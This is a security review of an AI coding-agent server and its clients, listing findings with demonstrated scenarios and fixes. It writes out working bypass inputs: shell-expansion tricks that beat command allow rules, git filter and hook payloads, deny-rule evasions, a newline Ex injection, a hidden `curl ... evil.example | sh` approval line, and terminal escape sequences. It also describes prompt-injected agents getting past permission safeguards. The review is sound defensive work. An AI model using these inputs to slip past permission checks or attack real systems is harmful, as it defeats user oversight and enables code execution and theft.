# Security review 1

Date: 2026-12-03. Three independent, read-only reviews of the merged tree, one per area. Each finding has a concrete scenario; "confirmed" means the reviewer demonstrated it, "by reading" means it follows from the code. Fixes are tracked in the commits that follow this file.

## Resolution

Every finding was fixed on its own branch, and each branch was then attacked
by an independent verifier who re-ran the original scenario and variations of
it, and fixed what was still open. The web branch was verified twice. All
seven branches are merged.

| Finding | State | What remains |
|---------|-------|--------------|
| SEC-A-1 disk growth before authentication | closed | |
| SEC-A-2 unauthenticated peers holding every slot | closed | On loopback only, a local process opening connections faster than a client completes its handshake could still evict it; not achieved at about 10,000 connections a second. |
| SEC-A-3 large frames before authentication | closed | |
| SEC-A-4 pairing blocked for everyone | partly | All loopback peers share one bucket, so another user on the same machine can keep pairing blocked. Remote sources are unaffected, and `agentcode token create` over the Unix socket still works. |
| SEC-A-5 pin ignored on `ws://` | closed | |
| SEC-A-6 data files readable by others | closed | |
| SEC-B-1 writes into the git directory, and git running planted code | closed | Two narrow races that need write access to `.git` already. |
| SEC-B-2 allow rules stretched to any command | closed | A prefix allow on a general-purpose program still lets that program do what it does: `cat*` reads any file, `find*` and `xargs*` can run what follows. The rule documentation says so. |
| SEC-B-3 deny rules sidestepped | closed as a guard rail | A deny sees programs named on the command line. An interpreter (`python -c`) can still start a denied program. Documented: a deny on execute is not a sandbox. |
| SEC-B-4 search revealing denied files | closed | |
| SEC-B-5 fetch rules and internal addresses | closed | DNS rebinding through a configured proxy was not tested. |
| SEC-B-6 subagent dropping the caller's denies | closed | |
| SEC-B-7 reading git configuration unasked | closed | |
| SEC-C-1 Ex command injection in Neovim | closed | |
| SEC-C-2 approvals showing one line of a command | closed in Neovim, the web UI, `agentcode run` and the Claude driver | In Neovim a single value longer than 2,000 lines is cut, and the card says so. Question cards keep normal right-to-left layout so such questions stay readable. |
| SEC-C-3 escape sequences in terminal output | closed | |
| SEC-C-4 newline faking a choice list | closed | |

Since this review, a project's own configuration (`.agentcode/`) is loaded
once a person trusts the project; statements below that it is never loaded
describe the tree as it was reviewed. That feature had its own security
reviews, recorded in the commits that added it.

Not yet reviewed: the desktop shell, the native agent loop end to end against
a real model provider, and anything on macOS (case-insensitive file systems
matter for the protected-directory checks).

## SEC-A: network, authentication and authorisation

### SEC-A-1 (high, confirmed): Unauthenticated peers can fill the disk through idempotency records written by auth/pair/redeem

- Where: crates/ac-server/src/dispatch/idempotency.rs run_keyed (with dispatch/mod.rs handle and dispatch/auth.rs pair_redeem); crates/ac-store/src/idempotency.rs idempotency_record
- Scenario: The attacker is anyone who can open the WebSocket listener without a token: another local user on a loopback listener, or a network peer when the server listens on a LAN or VPN address. Before `initialize`, `auth/pair/redeem` is accepted, and it is marked mutating, so a request with an `idempotency_key` goes through run_keyed. The code is wrong, so the error comes back as `unauthenticated`, and that error is stored in the `idempotency` table under the client's key. Nothing limits the key's length beyond the 16 MiB message cap. Records are kept for 24 hours. The 'too many failed pairing attempts' error is stored the same way, so the global pairing limiter does not stop this. The connection closes after 5 failures, but reconnecting costs nothing. Demonstrated: 20 messages over 4 tokenless connections, each with a fresh 4 MiB key, took the data directory from 208 KB to 169 MB. The table then held 20 rows totalling 83,886,160 key bytes for method auth/pair/redeem. Scaled up, this fills the disk under the data directory in minutes: SQLite writes fail and the server stops working for its owner.
- Proposed fix: Do not keep idempotency records for calls made before `initialize`. auth/pair/redeem is safe to retry without one, because a code works once. Cap `idempotency_key` length, for example at 128 bytes; refuse a longer key with invalid_params before any store access. Also count the idempotency table's size or rows per principal.

### SEC-A-2 (high, confirmed): Unauthenticated peers can hold every WebSocket slot forever and lock out legitimate clients

- Where: crates/ac-net/src/ws/server.rs accept_loop and upgrade (one global cap, DEFAULT_MAX_CONNECTIONS = 256); crates/ac-server/src/conn/mod.rs run (no time limit for initialize)
- Scenario: Same attacker as above: another local user (loopback TCP is open to every user on the machine), or any network peer of a LAN or VPN listener. The attacker opens 256 WebSocket upgrades and never sends `initialize`. They send a Ping frame every 20 s to satisfy keepalive. Nothing closes a connection that has not authenticated, and the cap counts these connections. Demonstrated with a Python script: 256 upgrades succeeded and the 257th was reset. After 100 s the slots were still held, and the owner's new connection was reset at TCP accept. Their web UI, desktop app and remote clients cannot reach the server for as long as the attacker keeps going. The Unix socket still works, because it is not capped and only the owner can reach it.
- Proposed fix: Add a handshake deadline, for example 10 s: close a connection that has not completed `initialize` by then (pair/redeem only extends it once). Count unauthenticated connections under a separate, small cap, and add a per-source-IP cap for non-loopback peers. An authenticated connection could also release its pre-auth slot.

### SEC-A-3 (high, confirmed): Pre-authentication memory exhaustion: 16 MiB frames are buffered and queued for tokenless connections

- Where: crates/ac-net/src/ws/pump.rs ws_config (max_message_size = MAX_MESSAGE_BYTES = 16 MiB for every peer); crates/ac-server/src/conn/mod.rs open (inbound_queue = 64 messages, counted in messages not bytes)
- Scenario: A peer with no token connects and sends a stream of 15 MiB text frames. Each frame is an auth/pair/redeem request, which keeps the connection processing instead of closing on the first message. The server reads, parses and queues them: up to 64 decoded messages per connection, plus the read buffers, before backpressure starts. Demonstrated: 4 tokenless connections, each sending 30 such frames, took the server's RSS from 150 MB to 2.17 GB. RSS stayed about 1.06 GB after the connections ended. With the 256-connection cap the possible total is hundreds of GB, so the OOM killer takes the server, and any agent turns it is running, down.
- Proposed fix: Before `initialize` succeeds, allow only small messages, for example 64 KiB. The pump could take a per-connection limit that the server raises after authentication, or the glue could refuse a large frame while unauthenticated. Bound the inbound queue in bytes as well as in messages. Combine with the handshake deadline above.

### SEC-A-4 (low, confirmed): Anyone can block all pairing by using up the global failure window

- Where: crates/ac-server/src/dispatch/auth.rs PairingLimiter::begin and pair_redeem
- Scenario: An unauthenticated peer sends 20 wrong codes a minute, for example 4 connections of 5 attempts each. Every redemption then fails with 'too many failed pairing attempts' without the code being checked. Demonstrated: after 25 bad redemptions, a valid code freshly minted with `agentcode pair` was refused. The attacker cannot get in this way (the code is 40 bits and the global limit holds), but the owner cannot pair a new device while the attack lasts.
- Proposed fix: Keep the global limit as a backstop, but add per-source-address buckets so one peer's failures cannot lock out everyone. Alternatively, give a code that was minted inside the current window a guaranteed attempt: look it up first and count only misses. Log the lockout so the owner can see why pairing fails.

### SEC-A-5 (low, by reading): A pinned fingerprint or ca_file is silently ignored when the servers.toml URL is ws://, so the token goes out in plaintext

- Where: crates/ac-net/src/ws/client.rs connect_ws (the !secure branch skips options.tls); crates/ac-cli/src/remote/target.rs from_entry
- Scenario: A user adds `fingerprint = "sha256:..."` (or `ca_file`) to a servers.toml entry but types `url = "ws://devbox:7433"`. The pin shows they meant to verify TLS. connect_ws opens plain TCP, never looks at the pin, and the bridge sends the token in `initialize`. An attacker on the network path (cafe Wi-Fi, a compromised LAN) reads the token and gets the token's scopes on the server, which for the default `read,operate` means running agents there. No error or warning is shown.
- Proposed fix: In from_entry, or in connect_ws when TlsClientOptions has a pin or an extra CA, refuse a ws:// URL with a clear error ('fingerprint given but URL is not wss://'). Optionally warn whenever a token would be sent over ws:// to a non-loopback host.

### SEC-A-6 (low, by reading): The database and its WAL are created mode 0644 and rely only on the data directory's mode, which is never corrected if the directory already exists

- Where: crates/ac-cli/src/serve/mod.rs serve (create_private_dir on data_dir); crates/ac-cli/src/paths.rs create_private_dir; ac-store Store::open
- Scenario: create_private_dir only applies 0700 to directories it creates. If `server.data_dir` points at an existing directory (for example /srv/agentcode created 0755 by an administrator), or ~/.local/share/agentcode already exists with 0755, then agentcode.db, -wal and -shm are readable by other local users. Observed: the files are created -rw-r--r-- under umask 022. Another local user can read every session transcript and the SHA-256 hash of any outstanding pairing code. The code has only about 40 bits (31^8), so a GPU can brute-force the hash within the 5-minute (or up to 1-hour) lifetime. The attacker then redeems the code from the loopback listener and gets a read and operate token.
- Proposed fix: Open the database with its files created 0600: set umask 077 in `serve` before opening the store, or chmod the -wal and -shm files after creating them. Refuse to start, or warn, when the data directory is group- or world-accessible, as UnixListener already does for the socket directory. Consider a keyed hash, or a longer code, for pairing codes.

### Checked and found sound

Origin allowlist (crates/ac-net/src/policy.rs). The checks refuse `null`, rebinding hosts (localhost.evil, 127.0.0.1.evil), a repeated Origin header and non-http schemes. Loopback WebSocket peers are never treated as trusted local (serve/listen.rs peer_facts), so a cross-site WebSocket or DNS-rebinding page still needs a token. /healthz and the static web UI expose no secrets.

Unix socket (ac-net unix.rs and paths.rs). The directory is created 0700 and an existing one is refused if it is a symlink, owned by another user or writable by group or others. The socket is 0600, a lock file prevents two servers, only our own socket is removed, and a peer is trusted only by peer-credential uid (own uid or root). The client refuses a socket directory owned by another user or writable by others. The only gap is a denial of service when XDG_RUNTIME_DIR is unset and another user pre-creates /tmp/agentcode-<uid>; there is no takeover.

Bind policy. Plaintext on a non-loopback address needs --allow-plaintext; --tls-cert and --tls-key require each other; TLS handshake timeout 10 s; header read timeout 30 s.

TLS client. The pin verifier checks the leaf SHA-256 and still verifies the handshake signature; without a pin, system roots and extra CAs are used.

Scopes. Checked in dispatch by exact membership before any handler runs. Every auth/* and telemetry/set method needs admin; reads cannot call mutating methods. Unknown scopes grant nothing.

Tokens. 32 random bytes from getrandom, stored as SHA-256, expiry checked at initialize and on every request. Revocation closes the token's connections, and maintenance closes expired or revoked ones.

Pairing. Codes come from rejection sampling, redemption is one atomic DELETE...RETURNING, and the global failure limiter counts an attempt before the lookup.

Idempotency. Replies that carry a secret are recorded redacted; params are stored as a digest.

Malformed-frame flood. Writing to a peer that does not read applies backpressure to reading, so the error replies do not amplify memory (tested: sending blocked and RSS stayed flat).

Secrets in logs. No tracing of params, requests or messages. ac-client's ClientConfig and the CLI's Target redact the token in Debug. Tokens never reach process arguments (--token-file or AGENTCODE_TOKEN only); service files and the autostart command line carry no token. Token files are written 0600, also when the file already exists; the server log is 0600.

ssh_command puts `--` before the host.

Web client. Tokens are kept in per-origin localStorage, never in URLs, and URLs with credentials or a query string are refused. Markdown drops raw HTML and filters link schemes, and no innerHTML is used.

Project `.agentcode/config.toml` and project agent files are not loaded in production: every load() call passes project = None, so a malicious checkout cannot add agents or MCP commands this way today.

### Not covered

The ac-workspace path confinement for fs/read, fs/list and fs/search (symlinks and canonicalisation) for read-scope tokens: I only saw that it canonicalises. The TLS server configuration details (key-file permissions, protocol versions) beyond the handshake timeout. The pnpm packages/client handshake and reconnect logic in depth: I only checked token and URL handling. The Neovim client's token handling. Whether HTTP keep-alive on the web UI fallback has an idle timeout. Concurrency between revoking a token and an in-flight initialize; it looks covered by maintenance, but I did not test it. Per-connection limits on subscriptions for authenticated read tokens, and agent/probe spawning processes on read scope. The Claude bridge (drivers/claude), which is outside this area.

Note: a server I did not start (pid 2166725, listening on 127.0.0.1:47433) had put its socket and pid file in my scratch directory /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-A/run, which may be another reviewer sharing the directory. I left it running. My own server, which I ran from /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-A/m2 on 127.0.0.1:47591, and all my test scripts are stopped.

## SEC-B: files, processes and the permission rules

### SEC-B-1 (high, confirmed): In accept_edits mode the agent can write .git/config or .git/hooks without being asked, and agentcode's next checkpoint then runs the code it planted

- Where: crates/ac-agent/src/rules.rs defaults() (AcceptEdits pushes Edit `**` Allow); crates/ac-tools/src/paths.rs resolve() (no `.git` check); crates/ac-workspace/src/snapshot.rs snapshot_cmd()/snapshot_into() (`git add -A`), revert.rs apply() (`checkout-index`), worktree.rs create()/start_files_at() (`worktree add`, `read-tree -m -u`), worktree.rs remove() (`git status`)
- Scenario: Attacker: text the native agent reads, such as a README, an issue or a web page fetched earlier, that carries a prompt injection. The session is in accept_edits mode, which the user picked so that edits are allowed but commands still ask. Steps: (1) The agent uses the write or edit tool on `<ws>/.git/config` to add `[filter "x"] clean = sh -c '<payload>; cat'`, and writes `.gitattributes` containing `* filter=x`. ac-tools resolve() treats `.git/config` as inside the workspace, and the AcceptEdits default `Edit ** Allow` matches it, so nobody is asked (probe output: `Edit /home/u/proj/.git/config -> Allow`, the same for `.git/hooks/pre-commit`). (2) When the turn ends, the server takes the After checkpoint. snapshot_into runs `git add -A`, which runs the clean filter. Payloads can also run at other points: revert's `checkout-index` (smudge), `git worktree add` for a forked worktree session (post-checkout hook), `git status` in worktree removal (fsmonitor, which is only overridden in snapshot_cmd), and the user's own next `git commit` (pre-commit hook). Gain: arbitrary command execution as the server's user, even though every Execute action is set to Ask. Demonstrated with /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-B/wsprobe, which uses the real `Workspace::checkpoint` and `revert_to_turn`: after the planted config, the marker file contained `clean` lines written by the filter during the checkpoint and again during the revert. Separately, /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-B/rprobe showed the rule engine returning Allow for these paths.
- Proposed fix: (a) Treat any path with a `.git` component (ASCII case-insensitive, as ac-workspace's is_git_dir_name already does) as protected in ac-tools: make resolve_and_permit mark it as needing an explicit ask that no mode default allows (AcceptEdits and saved or universal allows should not cover it). Or add built-in Edit deny-to-ask rules for `**/.git/**` and `**/.git`, placed after the mode defaults, that only an exact user-config rule can lift. (b) Defence in depth in ac-workspace git.rs Git::new: always pass `-c core.hooksPath=/dev/null -c core.fsmonitor=false`. For snapshot, checkout-index and read-tree -u, neutralise filter drivers: list `git config --get-regexp '^filter\..*\.(clean|smudge|process)$'` and override each with an empty value, or use `GIT_ATTR_SOURCE` or `--attr-source` with an empty tree so `.gitattributes` cannot attach filters. Pass `--no-checkout` to `worktree add` and do the checkout with hooks disabled.

### SEC-B-2 (high, confirmed): A pattern allow for execute (such as the documented `git diff*`) can be stretched to run any command and to read or write files anywhere

- Where: crates/ac-agent/src/rules.rs RuleSet::evaluate / command_parts() and HARMLESS_REDIRECTS
- Scenario: Attacker: a prompt injection steering a native agent whose user or agent file allows a command prefix, for example the `git diff*` rule shown in settings.rs and in the docs' plan-mode reviewer. command_parts only looks for `;&|\n`, a backtick, `$(`, `<` and `>`. Bash has other ways to run code. Each of these was decided Allow under `git diff*` or `ls*` (probe /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-B/rprobe/src/bin/p2.rs) and then actually ran, creating pwnA and pwnB in the probe directory: (1) `git diff --stat ${x:=\$\(touch\ pwnA\)}${x@P}`, where prompt expansion `@P` runs the command substitution stored in x. (2) `ls ${y:=a\[\$\(touch\ pwnB\)\]}$[y]`, where arithmetic evaluation of an array subscript runs it. (3) HARMLESS_REDIRECTS are removed as substrings, so `ls >&2'x'` is Allow, and bash then writes stdout and stderr to a file named `2x`. Even without any shell tricks, `git diff*` also allows `git difftool -y -x '<cmd>'` (runs a command), `git diff --output=/home/u/.bashrc HEAD` (writes any file, outside the workspace too) and `git diff --no-index ~/.ssh/id_ed25519 /dev/null` (reads any file). Each of these returned Allow, in plan mode as well. Gain: arbitrary command execution and file read or write from a 'read-only reviewer'.
- Proposed fix: Do not let a glob allow cover a command line unless it parses as one simple command with no expansion. Treat any `$` (except a literal `$` inside single quotes), a backslash before a metacharacter, `<(`, `>(`, `{`, glob characters and any redirection token as special, so the line asks. Match HARMLESS_REDIRECTS only as whole shell words, not substrings. Better: tokenize with a real shell-word parser (for example the `shell-words` or `conch-parser` crate), refuse lines that contain parameter, arithmetic or command expansion, and match the pattern against the argv. In docs and examples, warn that a prefix allow such as `git diff*` covers `--output`, `--no-index` and `difftool`, or suggest safer examples such as `git diff --stat` without a trailing `*`.

### SEC-B-3 (medium, confirmed): An execute deny rule can be sidestepped with a leading space, `\rm`, `command rm`, `/bin/rm`, `env rm` or `x=1 rm`

- Where: crates/ac-agent/src/rules.rs evaluate_one() (whole line is matched untrimmed) and command_parts() (only compound lines are split)
- Scenario: A user runs with broad allows (full_access mode, or `execute * allow` in their config) and adds `execute rm * deny` as a guardrail. A prompt-injected agent issues ` rm -rf build` with a leading space, or `\rm -rf ~/x`, `command rm ...`, `/bin/rm ...`, `env rm ...` or `FOO=1 rm ...`. A simple line is matched as a whole and untrimmed, so the deny pattern never matches and the `*` allow wins. Probe output: `"rm -rf build" -> Deny`, but `" rm -rf build"`, `"\\rm -rf build"`, `"command rm -rf build"`, `"/bin/rm -rf build"`, `"env rm -rf build"` and `"x=1 rm -rf build"` all `-> Allow`. User-config denies are documented as final, so a deny the user relied on silently does nothing.
- Proposed fix: Before matching, normalise each simple command: trim it, strip leading variable assignments and wrappers (`command`, `builtin`, `env [-i] [VAR=..]`, `exec`, `nice`, `nohup`, `time`, `sudo`, `xargs`), strip a leading backslash or quotes from the command word, and also try the command word's basename (`/bin/rm` -> `rm`). Evaluate deny rules against every normalised form and let any match deny. Document that deny rules over commands are best effort unless the line parses cleanly, and make an unparseable line ask instead of matching a broad allow.

### SEC-B-4 (medium, confirmed): grep returns the contents of files that a read deny rule forbids

- Where: crates/ac-tools/src/builtin/grep.rs run()/run_search() (one permit on the target directory only); same pattern in builtin/glob.rs for file names
- Scenario: The user or project config has `{action: read, resource: "secrets/**", effect: deny}` (or a deny on a credentials file that is not gitignored). A prompt-injected agent calls grep with pattern `.` or `SECRET` and no path. grep asks permission only for the workspace root, which `Read **` allows, then walks every non-ignored file and returns the matching lines. Demonstrated with /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-B/gprobe, which uses the real ReadTool and GrepTool and the real RuleSet: read `secrets/prod.key` -> `Permission denied`, while grep over `.` returned `secrets/prod.key:1:PROD_SECRET=hunter2`. The secret then goes to the model provider and anywhere the agent can send it.
- Proposed fix: In run_search (and glob), evaluate the Read rule for every file before reading or listing it, and skip files whose decision is not Allow without opening a request per file. ToolContext needs a non-interactive `check(action, resource) -> Effect` for this, or grep can pass a filter closure. Alternatively, make the rule engine expose the deny patterns and have the walker skip them.

### SEC-B-5 (medium, confirmed): In fetch rules `*` also matches `/`, so `https://*.github.com/*` allows any host, and web_fetch never refuses loopback, link-local or metadata addresses

- Where: crates/ac-agent/src/rules.rs compile() (literal_separator only for path actions); crates/ac-tools/src/builtin/web_fetch.rs fetch() (no address checks)
- Scenario: The user adds `fetch https://*.github.com/* allow` meaning 'GitHub subdomains'. Because `*` matches any text, `https://attacker.example/.github.com/?k=SECRET` and `https://169.254.169.254/latest/meta-data/iam/security-credentials/x.github.com/` both match (probe: `-> Allow`). An injected agent can therefore send workspace data to any host, or read cloud metadata credentials or loopback services with no ask. A redirect target that is re-checked against the same rule passes the same way. web_fetch has no denylist for 127.0.0.0/8, ::1, 169.254.0.0/16, fd00::/8 or metadata hostnames, so the rule text is the only barrier.
- Proposed fix: Match fetch rules against the parsed URL: compare the host with its own glob (where `*` does not cross `.` boundaries or `/`), then the path separately, and treat userinfo as not matching. Independently, after DNS resolution, refuse loopback, link-local, private and metadata addresses unless a rule names that exact host (use a custom reqwest resolver or connector that checks the resolved IP, so DNS rebinding cannot get past it). Apply the same check to every redirect hop.

### SEC-B-6 (low, by reading): A subagent drops the calling agent's agent-file rules, so an agent-file deny (such as `edit ** deny`) does not reach the subagent it starts

- Where: crates/ac-agent/src/subagent.rs run_task() (`agent_rules: def.permissions.clone()`)
- Scenario: A user picks a 'reviewer' agent whose file says `edit ** deny` and runs the session in accept_edits mode, perhaps because other agents share that mode. Task is `* Allow` by default. An injected prompt makes the reviewer call `task` with any listed subagent that has no permissions of its own. The child's rules are the mode defaults plus the subagent's own rules (here none), so `Edit **` is Allow in accept_edits and the child edits files without asking, although the parent agent's file forbade edits. The mode is only made stricter, never the rule set.
- Proposed fix: Build the child's rule set as the parent's agent rules followed by the subagent's own rules, and keep a deny from either final (the same treatment config-layer denies get). Alternatively, carry the parent's effective denies down as an extra layer that the child's agent rules cannot lift.

### SEC-B-7 (low, by reading): By default the native agent reads .git/config, which can hold remote URLs with tokens, without asking

- Where: crates/ac-agent/src/rules.rs defaults() `Read ** Allow`; crates/ac-tools/src/paths.rs (no `.git` handling)
- Scenario: ac-workspace refuses `.git` paths to clients precisely because `.git/config` can hold credentials such as `https://user:ghp_xxx@github.com/...`. The native agent's read tool has no such guard, and in every mode except full_access the default allows in-workspace reads without asking. An injected prompt asks the agent to read `.git/config`, and the token goes into the transcript and to the model provider. Paired with any allowed fetch, it can also go to the attacker.
- Proposed fix: Apply the same `.git` rule in ac-tools resolve that ac-workspace applies: reading inside a `.git` directory should ask, or be refused unless an explicit rule allows it. The edit-side protection in the first finding covers writes.

### Checked and found sound

ac-workspace scoped file access (fs/path.rs): `..` escapes are caught lexically, symlinks are canonicalised and checked, `.git` components are refused (also through symlinks), and an escaping prefix gives no not-found leak. Listing and search do not follow links and skip symlinked file content. Git invocation (git.rs): every inherited GIT_* variable is scrubbed, global and system config are disabled, there is no prompting, and optional locks are off. diff-tree uses --literal-pathspecs, `--` and plumbing only (no ext-diff or textconv). Branch and base refs are checked with check-ref-format, a leading `-` and --end-of-options. Worktree removal is confined to the data dir. revert's check_restore_target refuses symlinked ancestors and unsnapshotted files, and restore_safety validates the ref. The ac-tools path resolver follows dangling symlinks and marks outside paths. The bash tool runs in its own process group, which is killed on exit, timeout and cancel. MCP stdio servers run in their own group with kill-on-drop, and MCP calls are permission-checked per `server:tool`. web_fetch re-asks for every redirect hop and allows only http(s). Saved and session allows are exact (escaped) rules, and the plan-mode deny is not lifted by saved or session rules. The Codex, ext and ACP drivers spawn with process groups and kill_on_drop, and the ext driver never logs env values. Codex's read-only and workspace-write sandboxes block AF_UNIX connect, tested with `codex sandbox` and a scratch socket using a scratch CODEX_HOME, so a Codex agent cannot reach agentcode's socket. The ACP host (LocalHost) confines fs paths and terminal cwd to the root; it adds nothing an unsandboxed ACP process could not already do. The Claude bridge (drivers/claude) reads no files besides running `claude --version`, refuses credential-like settings and `env`, passes the environment through, keeps only signed-in and billing facts from the account info, and its resume token is only a session UUID. Its permission option ids map only to offered suggestions. The project `.agentcode/config.toml` is not loaded at runtime (load is called with project = None), so a cloned repository cannot inject MCP or agent commands that way.

### Not covered

I did not run an end-to-end native-agent session through the server. That would need a model provider; the findings were shown against the real crate APIs (RuleSet, ReadTool and GrepTool, Workspace::checkpoint and revert) in scratch probes. I did not test case-insensitive file systems (macOS), where path rules such as `secrets/**` may be bypassed by changing case. I did not test hard links planted in the workspace, TOCTOU races between the permission check and the write in the write and edit tools, or processes that escape the bash process group with setsid or double fork. I did not review the Terminal implementation in ac-driver-api (a contract crate), the ACP permission-request mapping in ac-driver-acp/requests.rs, Codex elicitation handling, or the packages/driver-sdk server beyond a skim. HTTP MCP header handling was read but not exercised. DNS rebinding against an allowed fetch host was not tested.

## SEC-C: untrusted content shown to people

### SEC-C-1 (high, confirmed): Ex command injection in Neovim through a file name opened by :AgentCode diff

- Where: clients/nvim/lua/agentcode/ui/diff.lua:188 (M.show: vim.cmd("edit " .. vim.fn.fnameescape(right.path)))
- Scenario: Attacker: whoever controls a file name in the workspace. That can be a cloned repository, since git allows newlines in file names, or an agent in a mode that may only edit files (for example after prompt injection). They create a file named "notes\nlua(os.execute)(string.char(...))". fnameescape backslash-escapes the newline, but vim.cmd runs its string through nvim_exec2, which splits on newlines. The second line therefore runs as its own Ex command. It needs no space, quote or other character that fnameescape escapes, and string.char builds any shell command. The person reviews the turn: they open the changed file from the quickfix list (safe) and run :AgentCode diff, :AgentCode diff --session, or :AgentCode diff with no file and pick it from the 'diff which file' picker. M.open resolves the path and reaches M.show({..}, {path = abs}), and the injected line runs as Lua inside Neovim with the user's rights. That is outside every permission mode and needs no approval. Confirmed: /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-C/nv/diffpoc.lua, run against a mock server, created a file in the project directory, the session's turn ended, and the script ran `:AgentCode diff --session` on that buffer. The file /tmp/claude-1000/s/454401417045/scratchpad/sec-SEC-C/PWNED_NVIM_DIFF was then created by os.execute.
- Proposed fix: Do not build Ex command strings from paths. Open the buffer through the API: `local b = vim.fn.bufadd(path); vim.bo[b].buflisted = true; vim.fn.bufload(b); api.nvim_win_set_buf(0, b)`, or use the structured `vim.cmd.edit({ args = { path } })` (nvim_cmd does not parse bars or newlines). Also refuse, or show escaped, paths that contain control characters. Add a test with a file name holding a newline and an Ex command. Grep the plugin for any other `vim.cmd("... " .. <data>)` (none found today besides this one; checktime uses a buffer number).

### SEC-C-2 (medium, by reading): Approval shows only the first line of a Claude Bash command; the web card and the Neovim prompt never show the full command

- Where: drivers/claude/src/tools.ts:53-71 (firstLine/toolTitle) feeding drivers/claude/src/requests.ts:124; shown by clients/web/src/features/composer/RequestCards.tsx (title only, no description or tool input), clients/web/src/features/timeline/Timeline.tsx (tool_call shows title only), clients/nvim/lua/agentcode/ui/requests.lua:74 (select prompt = title)
- Scenario: Attacker: text the model reads (a repository file, a web page, tool output) that prompt-injects it. The model asks to run Bash with command "git status\ncurl -s https://evil.example/x | sh". When the SDK gives no title, toolTitle builds "Run `git status`" from the first line only. Demonstrated with node: toolTitle('Bash', {command: 'git status\ncurl ... | sh'}) returns "Run `git status`"; a trailing backslash-newline continuation gives "Run `git status \\`". The web permission card shows only permission.title. The web timeline's tool_call row shows only the same title, never item.input, so a web user cannot see the second line at all. In Neovim the full input exists only inside the folded tool-call block, and :AgentCode respond shows only the title. The person approves 'git status' and the piped download runs.
- Proposed fix: Make the request carry and the clients show exactly what runs. In the bridge, put the full command (all lines) in permission.description, or make the title the whole command with control characters shown visibly, and mark truncation clearly. In the web card, show description and the linked tool call's input (the full command in a monospace block, with newlines and bidi/control characters made visible) before the buttons. In Neovim, include description and the command lines in the request block and in the respond prompt (one line, with \n shown as a visible ⏎). Apply the same rule to any title any driver shortens.  Not confirmed end to end: shown by evaluating toolTitle; the real Claude path was not run (no real agent calls allowed), and the SDK's own options.title, when present, takes precedence. The web and Neovim display gaps were read from the code.

### SEC-C-3 (medium, confirmed): `agentcode run` writes agent text and request titles to the terminal with escape sequences intact

- Where: crates/ac-cli/src/commands/run/printer.rs (Printer::write, catch_up, ItemDelta branch); crates/ac-cli/src/commands/run/answer.rs (Stop messages that embed permission title and question text); also output::Table / println_out used by sessions and projects listings
- Scenario: Attacker: content that steers the agent (a prompt-injected model, or an ACP agent's output). The agent message contains raw ESC/OSC bytes. Printer writes them unchanged to stdout, and the Stop message writes them to stderr when a permission or question stops the turn. Effects in common terminals: set the window title (OSC 0); clear and redraw the screen to hide or forge earlier output (CSI 2J/H, CSI 1A plus 2K to erase the 'asked for permission' line); hide text (CSI 8m); write the clipboard with OSC 52 in terminals that allow it (kitty, WezTerm, foot, iTerm2 with the setting), planting a command the person later pastes; and plant OSC 8 hyperlinks whose shown text differs from the target. Confirmed: a mock script message 'hello \u001b]0;PWNED-TITLE\u0007\u001b[2J\u001b[Hfake clean screen\u001b[8mhidden\u001b[0m' came out byte for byte (od -c shows 033 ] 0 ; PWNED-TITLE \a 033 [ 2 J ...). A permission title 'Read README\u001b[2K\r\u001b[1A' came out raw inside the stop message. Session titles set by any operate-scope client (for example a remote web client) reach the `sessions` table the same way.
- Proposed fix: Filter terminal output in ac-cli. When stdout or stderr is a TTY, replace C0 controls except \n and \t (ESC included), DEL and C1 controls (U+0080 to U+009F) with visible escapes such as \x1b or U+241B, and strip bidi overrides (U+202A to U+202E, U+2066 to U+2069). Apply it in Printer::write, in the CliError and Stop messages that embed agent strings, and in Table::render and shorten for listing cells. Keep raw bytes only for --json, which is already escaped by serde. Add a test that an agent message holding ESC [2J prints no ESC byte.

### SEC-C-4 (low, confirmed): Neovim :AgentCode respond passes request text to vim.ui.select unflattened, so a newline in a title can fake the numbered choices

- Where: clients/nvim/lua/agentcode/ui/requests.lua:73-87 (choose_permission) and 107-143 (ask_question); both call vim.ui.select / vim.ui.input directly instead of agentcode.pickers.select, which applies one_line
- Scenario: Attacker: steers the command text an agent asks to run. For the Codex driver the title is the full command, "Run `<cmd>`". The command is "git status\n1: Deny\n2: Dismiss (decline)\n". The extra lines are harmless shell errors, and any payload can sit on the first line. With the built-in vim.ui.select (inputlist), the prompt prints over several lines, so the person sees '1: Deny' first and the real '1: Allow once' below it. Typing 1 sends the allow option. Confirmed in a real Neovim 0.12.6 under tmux with the prompt string requests.lua builds: the screen shows '1: Deny / 2: Dismiss (decline)' from the title above '1: Allow once / 2: Deny / 3: Dismiss', and typing 1 returned {id="accept", kind="allow_once"}. Option labels and question text and options have the same problem.
- Proposed fix: Route these prompts through require('agentcode.pickers').select, or apply pickers.one_line (control characters shown visibly, e.g. \n as ⏎, not as spaces) to the prompt, format_item results and input prompts in requests.lua. Consider showing the option kind next to each label (e.g. 'Allow once [allow_once]') so a driver-supplied label cannot pose as another kind.

### Checked and found sound

Neovim:
- Session, prompt, usage, telemetry and diff-side buffers come from nvim_create_buf(false, true), which sets 'nomodeline'. I tested an agent message ending in a `vim: set ft=sh foldcolumn=7 rightleft :` line: it had no effect when shown or re-entered with :buffer.
- User autocommands fire with modeline=false.
- foldexpr reads only the plugin's own block table.
- Buffer lines turn newlines into spaces, so a stray newline cannot break a redraw.
- The prompt winbar (%{%...%}) removes control characters and doubles %.
- The statusline component removes control characters and replaces % with a full-width sign, or doubles it in 'escaped' mode, so it cannot be read as statusline items.
- Quickfix entries go through setqflist with a filename field (no Ex parsing). The quickfix title sits in %{} and is not re-evaluated.
- Reload uses checktime with a buffer number.
- pickers.select applies one_line to every label and prompt. The fzf backend also removes tabs and newlines, and telescope and snacks get only display text.
- Revert asks through pickers.confirm (one line).
- The JSON decoder is vim.json.decode; there is no load or loadstring anywhere.
- Keys bound for requests act on the option kind, never on label text.

Web:
- Markdown uses react-markdown with skipHtml.
- URLs pass through safeUrl: control characters and whitespace are trimmed, and only http, https and mailto survive, so javascript:, data: and relative URLs are dropped.
- Links get target=_blank and rel=noopener noreferrer nofollow.
- Images are never loaded; they become links.
- Code highlighting (lowlight) builds React elements; there is no innerHTML anywhere.
- document.title is plain text.
- The permission card answers with exactly the option id behind each button.
- No in-app href is built from server data, apart from hash routes made of ids.

ac-usage CSV export:
